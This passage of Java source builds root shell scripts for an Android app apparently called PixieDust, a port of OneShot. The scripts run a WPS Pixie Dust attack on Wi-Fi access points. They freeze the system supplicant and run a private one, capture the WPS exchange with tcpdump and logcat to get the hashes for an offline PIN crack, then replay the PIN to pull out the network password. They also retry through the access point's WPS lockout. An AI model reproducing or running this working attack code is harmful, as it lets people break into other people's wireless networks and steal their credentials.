                + "  LD_LIBRARY_PATH=$LDP \"$RUN\" -d -K -i\"$IF\" -D$DRIVER -c\"$CONF\" >> \"$BASE/os.err\" 2>&1 &\n"
                + "  SPID=$!\n"
                + "  echo \"$SPID\" > \"$BASE/spid\"\n"
                + "  i=0\n"
                + "  while [ ! -S \"$SOCK/$IF\" ] && [ $i -lt 60 ]; do\n"
                + "    kill -0 $SPID 2>/dev/null || break\n"
                + "    i=$((i+1)); sleep 0.15\n"
                + "  done\n"
                + "  [ -S \"$SOCK/$IF\" ] || return 1\n"
                // The socket appears even when a driver was rejected; a status
                // answer proves the interface is really driven. A framework
                // teardown in progress reports INTERFACE_DISABLED, so bring
                // wlan0 back up and keep polling instead of failing here.
                + "  i=0\n"
                + "  while [ $i -lt 10 ]; do\n"
                + "    case \"$(PIXIE_WPA_TIMEOUT_MS=1200 \"$WCLI\" -p \"$SOCK\" -i \"$IF\" status 2>/dev/null)\" in\n"
                + "      *INTERFACE_DISABLED*) upif ;;\n"
                + "      *wpa_state=*) return 0 ;;\n"
                + "    esac\n"
                + "    kill -0 $SPID 2>/dev/null || break\n"
                + "    i=$((i+1)); sleep 0.25\n"
                + "  done\n"
                + "  return 1\n"
                + "}\n"
                + "startdirect() {\n"
                + "  RUN=$REAL\n"
                + "  [ -n \"$RUN\" ] || RUN=$SRC\n"
                // OneShot runs its own wpa_supplicant next to the system one.
                // Android cannot: the framework's supplicant owns wlan0 and
                // WifiService tears the interface down as soon as it dies
                // (INTERFACE_DISABLED, then the private process exits). A
                // stopped process is invisible to that death handler while the
                // init service still reads "running", so wlan0 survives.
                + "  q=$(spids)\n"
                + "  for p in $q; do kill -STOP \"$p\" 2>/dev/null; done\n"
                + "  [ -n \"$q\" ] && echo \"$q\" > \"$BASE/frozen\"\n"
                + "  sleep 0.2\n"
                + "  upif\n"
                + "  [ -e \"/sys/class/net/$IF\" ] && IFACE=ok || IFACE=gone\n"
                + "  echo \"start freeze pids=$q iface=$IFACE t=$(date +%s)\" >> \"$BASE/start.dbg\"\n"
                + "  mark p_up\n"
                + "  DRIVER=nl80211\n"
                // A vendor binary run from su keeps the system linker config,
                // not the vendor namespace init uses; its own path still wins,
                // so run the resolved original rather than the copy. The
                // library line only helps the system-namespace case, and follows
                // the binary so an APEX library never shadows a vendor one.
                + "  case \"$RUN\" in /apex/*) LDP=/apex/com.android.wifi/lib64:/apex/com.android.wifi/lib ;;\n"
                + "    *) LDP=/vendor/lib64:/vendor/lib:/odm/lib64:/odm/lib:/system/lib64:/system/lib:/system_ext/lib64:/system_ext/lib:/product/lib64:/product/lib:/apex/com.android.wifi/lib64:/apex/com.android.wifi/lib ;;\n"
                + "  esac\n"
                // Some vendor builds lack CONFIG_ANDROID_LOG and send the -d
                // output to stderr; keep it, then append it to the log before
                // parsing, so those devices still yield AuthKey/Network Key.
                + "  : > \"$BASE/os.err\"\n"
                + "  if launch; then return 0; fi\n"
                // Second chance: the freeze did not hold on this ROM, so use the
                // classic handover — resume and stop the framework service, then
                // launch again on a really free interface.
                + "  killleft\n"
                + "  for p in $q; do kill -CONT \"$p\" 2>/dev/null; done\n"
                + "  if [ -n \"$SVC\" ]; then stop \"$SVC\" 2>/dev/null; fi\n"
                + "  STOPPED=1\n"
                + "  j=0\n"
                + "  r=$(spids)\n"
                + "  while [ -n \"$r\" ] && [ $j -lt 20 ]; do j=$((j+1)); sleep 0.1; r=$(spids); done\n"
                + "  r=$(spids)\n"
                + "  [ -n \"$r\" ] && kill -9 $r 2>/dev/null\n"
                + "  sleep 0.3\n"
                + "  DRIVER=wext\n"
                + "  if launch; then return 0; fi\n"
                + "  kill $SPID 2>/dev/null\n"
                + "  return 1\n"
                + "}\n"
                + "SCAN=$BASE/scan.txt\n"
                + "SID=\"\"\n"
                + "WD=\"\"\n"
                + "SPID=\"\"\n"
                + "DONE=\"\"\n"
                + "killleft() {\n"
                // The PID was saved when the private supplicant started. Match
                // the private config or the wrapper copy, never just the copy:
                // direct mode runs the vendor binary at its own path, and
                // leaving it alive blocks the stock service from starting.
                + "  p=$(cat \"$BASE/spid\" 2>/dev/null)\n"
                + "  rm -f \"$BASE/spid\"\n"
                + "  [ -n \"$p\" ] || return 0\n"
                + "  [ -d \"/proc/$p\" ] || return 0\n"
                + "  if ! grep -aq -e 'pixiedust/wpa.conf' \"/proc/$p/cmdline\" 2>/dev/null"
                + " && ! grep -aq -e 'pixiedust/wpa_bin' \"/proc/$p/cmdline\" 2>/dev/null; then\n"
                + "    return 0\n"
                + "  fi\n"
                + "  kill \"$p\" 2>/dev/null\n"
                + "  i=0\n"
                + "  while kill -0 \"$p\" 2>/dev/null && [ $i -lt 10 ]; do i=$((i+1)); sleep 0.1; done\n"
                + "  kill -9 \"$p\" 2>/dev/null\n"
                + "}\n"
                // waitpid polls with the kill builtin; no process is spawned.
                + "waitpid() {\n"
                + "  i=0\n"
                + "  while kill -0 \"$1\" 2>/dev/null && [ $i -lt 40 ]; do\n"
                + "    i=$((i+1))\n"
                + "    sleep 0.05\n"
                + "  done\n"
                + "}\n"
                + "stockup() {\n"
                + "  p=$(cat \"$BASE/spid\" 2>/dev/null)\n"
                + "  killleft\n"
                + "  [ -n \"$p\" ] && waitpid \"$p\"\n"
                + "  [ -n \"$REAL\" ] && umount \"$REAL\" 2>/dev/null\n"
                + "  m=$(cat \"$BASE/mount\" 2>/dev/null)\n"
                + "  [ -n \"$m\" ] && umount \"$m\" 2>/dev/null\n"
                + "  rm -f \"$BASE/mount\"\n"
                + "  umount /system/bin/wpa_supplicant 2>/dev/null\n"
                + "  umount /vendor/bin/hw/wpa_supplicant 2>/dev/null\n"
                // A frozen framework supplicant ignores SIGTERM until it is
                // resumed, so continue every pid before asking init to stop.
                + "  if [ -s \"$BASE/frozen\" ]; then\n"
                + "    for p in $(cat \"$BASE/frozen\"); do kill -CONT \"$p\" 2>/dev/null; done\n"
                + "    rm -f \"$BASE/frozen\"\n"
                + "  fi\n"
                + "  q=$(spids)\n"
                + "  for p in $q; do kill -CONT \"$p\" 2>/dev/null; done\n"
                + "  if [ -n \"$SVC\" ]; then stop \"$SVC\" 2>/dev/null; fi\n"
                + "  i=0\n"
                + "  q=$(spids)\n"
                + "  while [ -n \"$q\" ] && [ $i -lt 10 ]; do i=$((i+1)); sleep 0.1; q=$(spids); done\n"
                + "  if [ -n \"$SVC\" ]; then start \"$SVC\" 2>/dev/null; fi\n"
                + "  i=0\n"
                // Both the init socket and wlan0 itself must be back: after a
                // private run the socket can reappear while the framework is
                // still rebuilding the interface, and scans then fail.
                + "  while [ $i -lt 60 ]; do i=$((i+1)); [ -S \"$STOCK/$IF\" ] && [ -e \"/sys/class/net/$IF\" ] && break; sleep 0.25; done\n"
                // On Android 10+ the framework tears the interface down when
                // its supplicant dies; starting init again is not enough. A
                // Wi-Fi off/on is the one action that rebuilds wlan0 and the
                // stock control socket on every vendor HAL seen so far.
                + "  if [ ! -e \"/sys/class/net/$IF\" ] || [ ! -S \"$STOCK/$IF\" ]; then\n"
                + "    svc wifi disable 2>/dev/null\n"
                + "    sleep 2\n"
                + "    svc wifi enable 2>/dev/null\n"
                + "    i=0\n"
                + "    while [ $i -lt 60 ]; do i=$((i+1)); [ -S \"$STOCK/$IF\" ] && [ -e \"/sys/class/net/$IF\" ] && break; sleep 0.25; done\n"
                + "  fi\n"
                + "  if [ -n \"$SID\" ]; then \"$WCLI\" -p \"$STOCK\" -i \"$IF\" select_network \"$SID\" >/dev/null 2>&1\n"
                + "  else \"$WCLI\" -p \"$STOCK\" -i \"$IF\" reconnect >/dev/null 2>&1; fi\n"
                + "}\n"
                + "cleanup() {\n"
                + "  kill $TPID $LPID 2>/dev/null\n"
                + (keep
                // A finished capture hands the live supplicant to the verify pass;
                // every error path still puts the phone's own service back.
                ? "  if [ -f \"$BASE/keep\" ]; then rm -f \"$BASE/keep\"; else stockup; fi\n"
                : "  stockup\n")
                + "  kill $WD 2>/dev/null\n"
                + "  mark cleanup\n"
                // A guard or a forced exit must still leave one clear reason in
                // result.txt; explicit ERROR_* lines are checked before it.
                + "  [ -n \"$DONE\" ] || echo ERROR_TIMEOUT\n"
                + "}\n"
                + "trap cleanup EXIT INT TERM\n"
                // If the app or the supplicant stalls, fail within the app's own
                // timeout but still run cleanup, so the phone gets its Wi-Fi back.
                + "( sleep " + guardSeconds + "; kill -TERM $$ ) &\n"
                + "WD=$!\n"
                + "if [ \"$(settings get global wifi_on)\" != \"1\" ]; then svc wifi enable; sleep 6; fi\n"
                + "detect\n"
                + "mkdir -p \"$BASE\" \"$SOCK\"\n"
                + "chmod 777 \"$BASE\" 2>/dev/null\n"
                + (keep ? "rm -f \"$BASE/timing.txt\"\n" : "")
                + "rm -f \"$BASE/keep\" \"$BASE/handoff\" \"$BASE/mount\" \"$BASE/reg.txt\" \"$BASE\"/os-*.log \"$BASE\"/os-*.pcap \"$BASE/os.td.err\"\n"
                // The verify pass may reuse the capture's supplicant.  Its stderr
                // fd points at os.err, so deleting that file here would unlink
                // the only copy of the Network Key on vendor builds that do not
                // mirror -d output to logcat.  A fresh launch truncates os.err
                // itself, so stale bytes never leak into a cold start.
                + (keep ? "rm -f \"$BASE/os.err\"\n" : "")
                + "chown wifi:wifi \"$SOCK\" 2>/dev/null\n"
                + "chmod 770 \"$SOCK\" 2>/dev/null\n"
                // Android 5.x ships no wpa_cli/tcpdump: stage the bundled helpers
                // once. Re-copying ~2 MB on every attack was a visible pause.
                + "[ -x \"$BASE/wpa_cli\" ] || { cp \"$LIB/libpixie_wpa.so\" \"$BASE/wpa_cli\" 2>/dev/null; chmod 755 \"$BASE/wpa_cli\" 2>/dev/null; }\n"
                + "[ -x \"$BASE/tcpdump\" ] || { cp \"$LIB/libpixie_cap.so\" \"$BASE/tcpdump\" 2>/dev/null; chmod 755 \"$BASE/tcpdump\" 2>/dev/null; }\n"
                // The bundled helper honours PIXIE_WPA_TIMEOUT_MS. A system
                // wpa_cli does not, and a leftover one from a ROM or a Magisk
                // module can block forever on a half-started control socket.
                + "if [ -x \"$BASE/wpa_cli\" ]; then WCLI=$BASE/wpa_cli\n"
                + "elif command -v wpa_cli >/dev/null 2>&1; then\n"
                + "  SYSCLI=$(command -v wpa_cli 2>/dev/null)\n"
                + "  cat > \"$BASE/wpa_cli_t\" <<EOF\n"
                + "#!/system/bin/sh\n"
                + "R=$SYSCLI\n"
                + "\"\\$R\" \"\\$@\" &\n"
                + "p=\\$!\n"
                + "t=\\${PIXIE_WPA_TIMEOUT_MS:-4000}\n"
                + "n=\\$((t/100))\n"
                + "i=0\n"
                + "while kill -0 \"\\$p\" 2>/dev/null && [ \\$i -lt \\$n ]; do i=\\$((i+1)); sleep 0.1; done\n"
                + "if kill -0 \"\\$p\" 2>/dev/null; then kill -9 \"\\$p\" 2>/dev/null; exit 124; fi\n"
                + "wait \"\\$p\"\n"
                + "EOF\n"
                + "  chmod 755 \"$BASE/wpa_cli_t\" 2>/dev/null\n"
                + "  WCLI=$BASE/wpa_cli_t\n"
                + "else echo ERROR_NO_WPA_CLI; exit 19; fi\n"
                + "TCPDUMP=$(command -v tcpdump 2>/dev/null)\n"
                + "if [ -z \"$TCPDUMP\" ] && [ -x /system/xbin/tcpdump ]; then TCPDUMP=/system/xbin/tcpdump; fi\n"
                + "if [ -z \"$TCPDUMP\" ] && [ -x /system/bin/tcpdump ]; then TCPDUMP=/system/bin/tcpdump; fi\n"
                + "if [ -z \"$TCPDUMP\" ] && [ -x \"$BASE/tcpdump\" ]; then TCPDUMP=$BASE/tcpdump; fi\n"
                + "if [ -z \"$TCPDUMP\" ]; then echo ERROR_NO_TCPDUMP; exit 20; fi\n"
                + "echo \"WCLI=$WCLI\"\n"
                + "echo \"TCPDUMP=$TCPDUMP\"\n"
                + "export PIXIE_WPA_TIMEOUT_MS=3000\n"
                // The capture keeps its supplicant alive so the verify pass can
                // reuse it: a second cold start was the slowest part of a run.
                + "REUSE=0\n"
                + "[ -S \"$SOCK/$IF\" ] && \"$WCLI\" -p \"$SOCK\" -i \"$IF\" status >/dev/null 2>&1 && REUSE=1\n"
                + "if [ \"$REUSE\" = \"1\" ]; then\n"
                + "  echo REUSE=1\n"
                + "else\n"
                + "  step \"[INFO] Restarting the phone's Wi-Fi…\"\n"
                + (direct ? "" : ("  SID=\"\"\n"
                + "  for l in $(\"$WCLI\" -p \"$STOCK\" -i \"$IF\" status 2>/dev/null); do"
                + " case \"$l\" in id=*) SID=${l#id=} ;; esac; done\n"))
                + "  killleft\n"
                + "  rm -f \"$SOCK\"/* 2>/dev/null\n"
                + "  [ -n \"$REAL\" ] && umount \"$REAL\" 2>/dev/null\n"
                + "  umount /system/bin/wpa_supplicant 2>/dev/null\n"
                + "  umount /vendor/bin/hw/wpa_supplicant 2>/dev/null\n"
                // The stock service is not stopped here: startdirect freezes it
                // instead, because its death is what makes WifiService tear
                // wlan0 down before the private registrar can use it.
                + "  mark p_stopped\n"
                + (wrap
                ? "  if [ -z \"$SRC\" ]; then echo ERROR_NO_BINARY; exit 10; fi\n"
                + "  if [ ! -s \"$BIN\" ]; then cp \"$SRC\" \"$BIN\" 2>/dev/null; chmod 755 \"$BIN\" 2>/dev/null; fi\n"
                + "  if [ ! -s \"$BIN\" ]; then echo ERROR_NO_BINARY; exit 10; fi\n"
                : "  if [ -z \"$REAL\" ] && [ -z \"$SRC\" ]; then echo ERROR_NO_BINARY; exit 10; fi\n")
                + "  cat > \"$CONF\" <<EOF\n"
                + "ctrl_interface=$SOCK\n"
                // Vendor builds drop to user wifi before creating the socket,
                // so a group of root makes them exit silently: the directory is
                // wifi:wifi instead, and the app's helper runs as root.
                + "update_config=1\n"
                + "ap_scan=1\n"
                + "device_name=PixieDust\n"
                + "manufacturer=PixieDust\n"
                + "model_name=PixieDust\n"
                + "config_methods=physical_display virtual_push_button\n"
                // Without this, several builds keep the received PSK in memory
                // only, so the save_config fallback writes no psk= line.
                + "wps_cred_processing=1\n"
                + "EOF\n"
                + "  chmod 666 \"$CONF\"\n"
                + "  mark p_ready\n"
                // The real binary is always tried first: running it under su
                // works from Android 5 through 14 and needs no init-service
                // wrapper. On Android 6-9 a wrapper is kept as a second chance
                // for ROMs where the framework insists on owning the service.
                + (!wrap
                ? "  startdirect || { echo ERROR_NO_SUPPLICANT; exit 18; }\n"
                + "  mark p_sock\n"
                : "  if ! startdirect; then\n"
                + "    DRIVER=nl80211\n"
                + "    TARGET=$REAL\n"
                + "    [ -n \"$TARGET\" ] || TARGET=$SRC\n"
                + "    cat > \"$WRAP\" <<EOF\n"
                + "#!/system/bin/sh\n"
                + "exec \"$BIN\" -d -K -i\"$IF\" -D$DRIVER -c\"$CONF\" -g\"$GLOBAL\"\n"
                + "EOF\n"
                + "    chmod 755 \"$WRAP\"\n"
                + "    if mount --bind \"$WRAP\" \"$TARGET\" 2>/dev/null; then\n"
                + "      echo \"$TARGET\" > \"$BASE/mount\"\n"
                + "      if [ -n \"$SVC\" ]; then start \"$SVC\" 2>/dev/null; fi\n"
                + "      i=0\n"
                + "      while [ ! -S \"$SOCK/$IF\" ] && [ $i -lt 15 ]; do i=$((i+1)); sleep 1; done\n"
                + "    fi\n"
                + "    if [ ! -S \"$SOCK/$IF\" ]; then\n"
                + "      umount \"$TARGET\" 2>/dev/null\n"
                + "      rm -f \"$BASE/mount\"\n"
                + "      echo ERROR_WRAP_FAILED\n"
                + "      echo ERROR_NO_SUPPLICANT\n"
                + "      exit 18\n"
                + "    fi\n"
                + "  fi\n"
                + "  mark p_sock\n")
                + "fi\n"
                + "step \"[OK] WPS helper is ready\"\n"
                + "W=\"$WCLI -p $SOCK -i $IF\"\n"
                + "$W status >/dev/null 2>&1\n"
                + "mark preamble\n"
                + "";
    }

    /**
     * Waits for the target BSSID to show up in a managed scan. On Android 5.x
     * the wait is only a quick sanity check: WPS_REG runs its own scan, so the
     * old 20-second loop just delayed the exchange.
     */
    private static String waitForBss(String bssid, boolean scan) {
        boolean direct = android.os.Build.VERSION.SDK_INT <= 22;
        if (!scan) {
            // The supplicant still holds the capture's scan results, and WPS_REG
            // scans again on its own; this pass needs no extra second.
            return ""
                    + "upif\n"
                    + "echo \"SCAN_TRY=0 FOUND=1\"\n"
                    + "mark scan\n"
                    + "";
        }
        int tries = direct ? 3 : 20;
        String pause = direct ? "0.6" : "1";
        return ""
                + "step \"[INFO] Scanning for the target…\"\n"
                // A scan into a disabled interface returns the previous run's
                // results, and the target then looks present when it is not.
                + "waitenabled\n"
                + "FOUND=0\n"
                + "i=0\n"
                + "while [ $i -lt " + tries + " ]; do\n"
                + "  i=$((i+1))\n"
                // The first scan often lands while the framework is still
                // re-enabling the interface, and the driver drops it. Ask
                // again on every pass; a scan already in flight is ignored.
                + "  $W scan >/dev/null 2>&1\n"
                + "  sleep " + pause + "\n"
                + "  $W scan_results > \"$SCAN\" 2>&1\n"
                + "  if grep -qi \"" + bssid + "\" \"$SCAN\"; then FOUND=1; break; fi\n"
                + "done\n"
                + "echo \"SCAN_TRY=$i FOUND=$FOUND\"\n"
                + (direct ? "" : "if [ $FOUND -ne 1 ]; then echo ERROR_NO_BSS; exit 12; fi\n")
                + "upif\n"
                + "mark scan\n"
                + "";
    }

    /** Single-quotes one literal for the shell, keeping app paths intact. */
    private static String shellQuote(String value) {
        String text = value == null ? "" : value.replace("\r", "").replace("\n", "");
        return "'" + text.replace("'", "'\\''") + "'";
    }

    private static String captureScript(String bssid, int waitSeconds, String logFile,
                                        String stepFile, String libDir, String pcapFile) {
        // OneShot keeps a single supplicant for the whole attack: the PIN
        // exchange and the PSK exchange share it. Restarting the framework
        // between the two was the slowest step and the exact moment WifiService
        // re-adds wlan0, so the second WPS_REG often landed on a disabled
        // interface. Every API level now hands the live supplicant over; the
        // verify pass falls back to a cold start only when it really died.
        return ""
                + commonPreamble(waitSeconds + 75, libDir, true, stepFile)
                + waitForBss(bssid, true)
                + "echo STEP=scan\n"
                + "VAULT=" + shellQuote(pcapFile) + "\n"
                + "WLOG=" + shellQuote(logFile) + "\n"
                + "step \"[INFO] Capturing the WPS exchange…\"\n"
                + "logcat -c 2>/dev/null\n"
                + "logcat -v threadtime -f \"$WLOG\" &\n"
                + "LPID=$!\n"
                + "sleep 0.15\n"
                + "chmod 644 \"$WLOG\" 2>/dev/null\n"
                + ""
                // OneShot needs the keys, not the radio: tcpdump must really bind.
                + "TPID=\"\"\n"
                + "TRIES=0\n"
                + "while [ $TRIES -lt 6 ]; do\n"
                + "  TRIES=$((TRIES+1))\n"
                + "  rm -f \"$VAULT\" \"$BASE/os.td.err\"\n"
                + "  \"$TCPDUMP\" -i \"$IF\" -nn -s 0 -U -w \"$VAULT\" > \"$BASE/os.td.err\" 2>&1 &\n"
                + "  TPID=$!\n"
                + "  sleep 0.25\n"
                // tcpdump buffers its 24-byte header; a 0-byte file just means
                // no frame yet. Only a dead process is a real failure.
                + "  if kill -0 $TPID 2>/dev/null; then\n"
                + "    echo \"TCPDUMP_TRY=$TRIES ok\"\n"
                + "    break\n"
                + "  fi\n"
                + "  echo \"TCPDUMP_TRY=$TRIES failed: $(grep -a -m1 -e . \"$BASE/os.td.err\" 2>/dev/null)\"\n"
                + "  kill $TPID 2>/dev/null\n"
                + "  upif\n"
                + "  sleep 0.4\n"
                + "done\n"
                + "if [ -z \"$TPID\" ] || ! kill -0 $TPID 2>/dev/null; then echo ERROR_TCPDUMP; exit 16; fi\n"
                + "echo STEP=tcpdump\n"
                + "mark tcpdump\n"
                + "\n"
                + "wpsreg \"" + bssid + "\" \"" + DUMMY_PIN + "\" \"$WLOG\"\n"
                + "RC=$?\n"
                + "echo STEP=reg\n"
                + "mark reg\n"
                + "REG=$(cat \"$BASE/reg.txt\" 2>/dev/null)\n"
                + "echo \"REG=$REG\"\n"
                // A supplicant compiled without CONFIG_WPS answers UNKNOWN
                // COMMAND; that is a different problem from an AP refusing WPS.
                + "case \"$REG\" in\n"
                // Case-insensitive without tr (missing from Android 5.1).
                + "  *[Uu][Nn][Kk][Nn][Oo][Ww][Nn]*) echo ERROR_WPS_UNSUPPORTED; exit 17 ;;\n"
                + "  *[Oo][Kk]*) ;;\n"
                + "  *) echo ERROR_WPS_REG; exit 17 ;;\n"
                + "esac\n"
                + "[ $RC -eq 17 ] && { echo ERROR_WPS_REG; exit 17; }\n"
                + ""
                // OneShot keeps reading until the transaction ends; stopping
                // at a fixed deadline lost slow exchanges. M3 is the goal, so
                // leave as soon as it is in, and only give up early when even
                // M1 never arrived (the AP is not answering WPS at all).
                + "i=0\n"
                + "while [ $i -lt 100 ]; do\n"
                + "  sleep 0.3\n"
                + "  i=$((i+1))\n"
                // The "Received M3" line is printed before the M3 attributes
                // are dumped.  Cancelling in the same breath used to clip
                // E-Hash1/E-Hash2 on slower phones, and then the offline
                // search reported a partial capture instead of a PIN.
                + "  if grep -a 'Received M3' \"$WLOG\" >/dev/null 2>&1; then\n"
                + "    j=0\n"
                + "    while [ $j -lt 10 ]; do\n"
                + "      if grep -a 'E-Hash1 - hexdump' \"$WLOG\" >/dev/null 2>&1 && grep -a 'E-Hash2 - hexdump' \"$WLOG\" >/dev/null 2>&1; then break; fi\n"
                + "      sleep 0.2\n"
                + "      j=$((j+1))\n"
                + "    done\n"
                + "    break\n"
                + "  fi\n"
                + "  if grep -a 'Received WSC_NACK' \"$WLOG\" >/dev/null 2>&1; then break; fi\n"
                + "  if grep -a 'Network Key - hexdump' \"$WLOG\" >/dev/null 2>&1; then break; fi\n"
                + "  if [ $i -ge 50 ] && ! grep -a 'Received M1' \"$WLOG\" >/dev/null 2>&1; then break; fi\n"
                + "done\n"
                + "mark m3\n"
                + "sleep 0.15\n"
                + "echo \"WAITED=$i\"\n"
                + "$W wps_cancel >/dev/null 2>&1\n"
                + "sleep 0.1\n"
                + "kill $TPID 2>/dev/null\n"
                + "kill $LPID 2>/dev/null\n"
                + "sleep 0.2\n"
                // Fold the supplicant's own stderr into the log for vendor
                // builds that do not copy it to logcat.
                + "cat \"$BASE/os.err\" >> \"$WLOG\" 2>/dev/null\n"
                + "chmod 644 \"$WLOG\" \"$VAULT\" 2>/dev/null\n"
                + "chmod 777 \"$BASE\" \"$SOCK\" 2>/dev/null\n"
                + "AUTH=$(grep -a -c 'AuthKey - hexdump' \"$WLOG\" 2>/dev/null)\n"
                + "M1=$(grep -a -c 'Received M1' \"$WLOG\" 2>/dev/null)\n"
                + "M3=$(grep -a -c 'Received M3' \"$WLOG\" 2>/dev/null)\n"
                + "echo \"PCAP=$VAULT\"\n"
                + "echo \"LOG=$WLOG\"\n"
                + "echo \"AUTHKEY_LINES=$AUTH\"\n"
                + "echo \"M1_LINES=$M1\"\n"
                + "echo \"M3_LINES=$M3\"\n"
                // wc is not on Android 5.1; the app stats the pcap itself,
                // and it can read it now that the file lives in app storage.
                + "if [ -z \"$AUTH\" ] || [ \"$AUTH\" -eq 0 ]; then echo ERROR_NO_AUTHKEY; exit 14; fi\n"
                + "mark capture\n"
                // Hand the live supplicant to the verify pass; cleanup() leaves it
                // running only when this marker exists.
                + "touch \"$BASE/keep\"\n"
                // The app can die between the offline crack and the PSK exchange.
                // Nothing would then resume the frozen framework supplicant, so a
                // detached watchdog hands the radio back after a bounded wait.
                // verify() deletes this marker as soon as it takes over.
                + "touch \"$BASE/handoff\"\n"
                + "( sleep 180; if [ -f \"$BASE/handoff\" ]; then rm -f \"$BASE/handoff\"; stockup; fi ) &\n"
                + "DONE=1\n"
                + "echo DONE\n"
                + "";
    }

    private static String verifyScript(String bssid, String pin, int waitSeconds, String logFile,
                                       String stepFile, String libDir) {
        // WPS_REG scans for the BSS itself, exactly like OneShot, so neither
        // path needs the explicit scan. On Android 6+ that loop alone cost up
        // to 20 s before the first M1 and was the longest wait of this stage.
        return ""
                + commonPreamble(waitSeconds + 100, libDir, false, stepFile)
                + waitForBss(bssid, false)
                + "VLOG=" + shellQuote(logFile) + "\n"
                + "logcat -c 2>/dev/null\n"
                + "logcat -v threadtime -f \"$VLOG\" &\n"
                + "LPID=$!\n"
                + "sleep 0.15\n"
                + "chmod 644 \"$VLOG\" 2>/dev/null\n"
                // OneShot opens the exchange again on the same supplicant and
                // stops at the first answer. A capture with the reserve PIN
                // leaves the AP's own WPS state "setup locked" for a while, and
                // a NACK that arrives before M3 is that lock, not a wrong PIN:
                // wait it out instead of reporting the recovered PIN as refused.
                + "TRY=0\n"
                + "REG=\"\"\n"
                + "STATE=\"\"\n"
                + "while [ $TRY -lt 3 ]; do\n"
                + "  TRY=$((TRY+1))\n"
                + "  if [ $TRY -gt 1 ]; then\n"
                + "    $W wps_cancel >/dev/null 2>&1\n"
                // Vendor lockouts are short but not uniform; give the AP the
                // time it asked for instead of hammering a locked WPS engine.
                + "    if [ $TRY -eq 2 ]; then sleep 10; else sleep 25; fi\n"
                + "  fi\n"
                // The framework can reload the driver after it notices the stock
                // supplicant missing; wpsreg waits for the interface to come
                // back instead of sending WPS into a disabled iface.
                + "  wpsreg \"" + bssid + "\" \"" + pin + "\" \"$VLOG\"\n"
                + "  RC=$?\n"
                + "  REG=$(cat \"$BASE/reg.txt\" 2>/dev/null)\n"
                + "  case \"$REG\" in\n"
                // Case-insensitive without tr (missing from Android 5.1).
                + "    *[Uu][Nn][Kk][Nn][Oo][Ww][Nn]*) echo \"REG=$REG\"; echo ERROR_WPS_UNSUPPORTED; exit 17 ;;\n"
                + "    *[Oo][Kk]*) ;;\n"
                + "    *) echo \"REG=$REG\"; echo ERROR_WPS_REG; exit 17 ;;\n"
                + "  esac\n"
                + "  [ $TRY -eq 1 ] && mark reg\n"
                + "  NACK0=$(grep -a -c 'Received WSC_NACK' \"$VLOG\" 2>/dev/null)\n"
                + "  M30=$(grep -a -c 'Received M3' \"$VLOG\" 2>/dev/null)\n"
                + "  i=0\n"
                + "  STATE=\"\"\n"
                // Same as OneShot: read until the transaction ends (COMPLETED,
                // the Network Key, or a NACK), not for a fixed 8 seconds.
                + "  while [ $i -lt 48 ]; do\n"
                + "    sleep 0.25\n"
                + "    i=$((i+1))\n"
                + "    STATE=\"\"\n"
                + "    for l in $($W status 2>&1); do case \"$l\" in wpa_state=*) STATE=${l#wpa_state=} ;; esac; done\n"
                + "    if [ \"$STATE\" = \"COMPLETED\" ]; then break; fi\n"
                // The credential dump is the last thing this exchange prints;
                // logcat was cleared, so the first hit cannot be stale.
                + "    if grep -a 'Network Key - hexdump' \"$VLOG\" >/dev/null 2>&1; then break; fi\n"
                + "    NACKN=$(grep -a -c 'Received WSC_NACK' \"$VLOG\" 2>/dev/null)\n"
                + "    if [ -n \"$NACKN\" ] && [ \"$NACKN\" != \"$NACK0\" ]; then break; fi\n"
                + "  done\n"
                + "  echo \"TRY=$TRY WAIT=$i STATE=$STATE\"\n"
                + "  if grep -a 'Network Key - hexdump' \"$VLOG\" >/dev/null 2>&1; then break; fi\n"
                + "  [ \"$STATE\" = \"COMPLETED\" ] && break\n"
                + "  LOCK=$(grep -a -c -e 'config_error=15' -e 'config_error=13' -e 'config_error=12' \"$VLOG\" 2>/dev/null)\n"
                + "  if [ -n \"$LOCK\" ] && [ \"$LOCK\" != \"0\" ] && [ \"$M30\" = \"0\" ]; then\n"
                + "    echo LOCKED=wait\n"
                + "    continue\n"
                + "  fi\n"
                + "  break\n"
                + "done\n"
                + "echo \"REG=$REG\"\n"
                + "$W save_config >/dev/null 2>&1\n"
                + "sleep 0.1\n"
                + "kill $LPID 2>/dev/null\n"
                + "sleep 0.2\n"
                + "cat \"$BASE/os.err\" >> \"$VLOG\" 2>/dev/null\n"
                + "chmod 644 \"$VLOG\" 2>/dev/null\n"
                + "chmod 777 \"$BASE\" \"$SOCK\" 2>/dev/null\n"
                + "$W wps_cancel >/dev/null 2>&1\n"
                + "PSK=\"\"\n"
                + "SRCPSK=\"\"\n"
                // sed/head/tr are missing from Android 5.1; the config is small,
                // so read it line by line and take the last psk in the file.
                // wpa_supplicant indents the key and may emit a commented
                // "#psk=" first, so match the real key, not that comment.
                + "grep -a -e '^[[:space:]]*psk=' \"$CONF\" > \"$BASE/psk.txt\" 2>/dev/null\n"
                + "while IFS= read -r l; do PSK=${l#*psk=}; done < \"$BASE/psk.txt\" 2>/dev/null\n"
                + "PSK=${PSK#\\\"}\n"
                + "PSK=${PSK%\\\"}\n"
                + "[ -n \"$PSK\" ] && SRCPSK=config\n"
                // Only a complete hexdump counts: logcat can clip the final
                // duplicate of the credential dump, and half a passphrase is
                // worse than an empty one.
                + "LAST=\"\"\n"
                + "grep -a -e 'Network Key - hexdump' \"$VLOG\" > \"$BASE/netkey.txt\" 2>/dev/null\n"
                + "while IFS= read -r l; do\n"
                + "  LEN=${l#*len=}\n"
                + "  LEN=${LEN%%)*}\n"
                + "  case \"$LEN\" in ''|*[!0-9]*) continue ;; esac\n"
                + "  HEX=${l#*): }\n"
                + "  set -- $HEX\n"
                + "  [ \"$#\" = \"$LEN\" ] && LAST=$l\n"
                + "done < \"$BASE/netkey.txt\"\n"
                + "NETKEY_LEN=\"\"\n"
                + "NETKEY=\"\"\n"
                + "if [ -n \"$LAST\" ]; then\n"
                + "  NETKEY_LEN=${LAST#*len=}\n"
                + "  NETKEY_LEN=${NETKEY_LEN%%)*}\n"
                + "  NETKEY=${LAST#*): }\n"
                + "fi\n"
                // wps_cred_processing keeps the received credential in the
                // supplicant too.  save_config is denied by SELinux on some
                // enforcing builds, so ask the running process for the key it
                // would actually use before giving up.
                + "if [ -z \"$PSK\" ]; then\n"
                + "  $W list_networks > \"$BASE/nets.txt\" 2>/dev/null\n"
                + "  while IFS= read -r nl; do\n"
                + "    set -- $nl\n"
                + "    case \"$1\" in ''|*[!0-9]*) continue ;; esac\n"
